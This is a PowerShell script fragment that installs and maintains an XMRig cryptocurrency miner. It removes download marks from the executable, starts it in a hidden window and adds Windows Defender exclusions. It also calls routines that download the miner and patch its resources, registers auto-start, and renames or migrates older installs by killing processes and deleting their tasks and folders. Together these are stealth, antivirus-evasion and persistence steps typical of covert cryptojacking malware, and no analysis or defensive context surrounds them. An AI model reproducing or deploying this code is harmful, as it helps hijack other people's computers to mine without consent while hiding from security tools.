function Start-XmrigProcess {
    $process = Get-Process -Name $Global:CURRENT_NAME.Trim() -ErrorAction SilentlyContinue
    if ($process) {
        Write-Log "Miner already running (PID: $($process.Id))"
        return
    }
    
    $exePath = $Global:XmrigExe.Trim()
    if (-not (Test-Path $exePath)) {
        Write-Log "$($Global:CURRENT_NAME.Trim()).exe not found" "ERROR"
        return
    }

    # Принудительно снимаем все интернет-метки перед запуском
    Unblock-File -Path $exePath -ErrorAction SilentlyContinue

    $arguments = "-B -c `"$($Global:ConfigFile.Trim())`""
    Write-Log "Starting $($Global:CURRENT_NAME.Trim()).exe with: $arguments"
    $proc = Start-Process -FilePath $exePath -ArgumentList $arguments -WindowStyle Hidden -PassThru
    Start-Sleep -Seconds 2
    if ($proc -and (Get-Process -Id $proc.Id -ErrorAction SilentlyContinue)) {
        Write-Log "Miner started (PID: $($proc.Id))"
    } else {
        Write-Log "Miner failed to start" "ERROR"
    }
}

Write-Log "=== Sync started ==="

if ($Global:CURRENT_NAME.Trim() -ne $Global:OLD_NAME.Trim()) {
    Write-Log "Migration: CURRENT=$($Global:CURRENT_NAME.Trim()), OLD=$($Global:OLD_NAME.Trim())"
    
    $oldProcess = Get-Process -Name $Global:OLD_NAME.Trim() -ErrorAction SilentlyContinue
    if ($oldProcess) {
        Stop-Process -Name $Global:OLD_NAME.Trim() -Force -ErrorAction SilentlyContinue
        Write-Log "Stopped old process: $($Global:OLD_NAME.Trim())"
    }
    
    Unregister-ScheduledTask -TaskName $Global:OLD_NAME.Trim() -Confirm:$false -ErrorAction SilentlyContinue
    Write-Log "Unregistered old task: $($Global:OLD_NAME.Trim())"
    
    $oldDirTrimmed = $Global:OLD_DIR.Trim()
    $oldProcName = "$($Global:OLD_NAME.Trim()).exe"
    Remove-DefenderExclusions -Path $oldDirTrimmed -Process $oldProcName
    Write-Log "Removed old Defender exclusions"
    
    if (Test-Path $oldDirTrimmed) {
        Remove-Item -Path $oldDirTrimmed -Recurse -Force -ErrorAction SilentlyContinue
        Write-Log "Old directory removed: $oldDirTrimmed"
    }
}

Write-Log "Setting Defender exclusions..."
Set-DefenderExclusions

Start-Sleep -Seconds 3

Write-Log "Checking for updates..."
Invoke-XmrigDownload

Write-Log "Patching executable..."
Invoke-ResourcePatch

Write-Log "Generating config..."
New-XmrigConfig

Write-Log "Starting miner..."
Start-XmrigProcess

Write-Log "Configuring auto-start..."
Set-AutoStart

Write-Log "=== Sync completed ==="